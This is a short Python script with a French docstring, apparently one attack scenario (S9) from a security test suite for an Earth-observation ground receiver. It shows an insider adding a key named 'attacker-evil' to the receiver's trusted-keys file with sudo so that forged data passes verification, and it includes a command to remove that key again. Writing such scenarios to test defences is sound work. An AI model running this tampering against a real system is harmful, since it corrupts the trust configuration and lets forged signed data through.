"""S9 - Alteration de la configuration par un initie (tourne SUR eo-receiver).

Plutot que de voler la cle du segment sol, un initie sur le recepteur ajoute SA PROPRE cle au
magasin de confiance : il peut alors signer n'importe quoi lui-meme. (Variante : relacher une regle
de policy.json.) La cryptographie de la couche 1 est intacte -- c'est la CONFIANCE qu'on a
corrompue.

    sudo python3 tamper_config.py /etc/eo-receiver/trusted_keys.json add  attacker-evil <pubkey_hex>
    sudo python3 tamper_config.py /etc/eo-receiver/trusted_keys.json remove attacker-evil
"""
import json
import sys


def main():
    path, action, key_id = sys.argv[1], sys.argv[2], sys.argv[3]
    d = json.load(open(path, encoding="utf-8"))
    d.setdefault("keys", [])
    d["keys"] = [k for k in d["keys"] if k.get("key_id") != key_id]   # enleve toute entree existante
    if action == "add":
        pub = sys.argv[4]
        d["keys"].append({"key_id": key_id, "public_key_hex": pub, "status": "active",
                          "allowed_sensors": ["WV-VHR"],
                          "valid_from": "2026-01-01T00:00:00Z", "valid_until": "2027-01-01T00:00:00Z"})
    json.dump(d, open(path, "w", encoding="utf-8"), indent=2)
    print(f"{action} {key_id} in {path}")


if __name__ == "__main__":
    main()
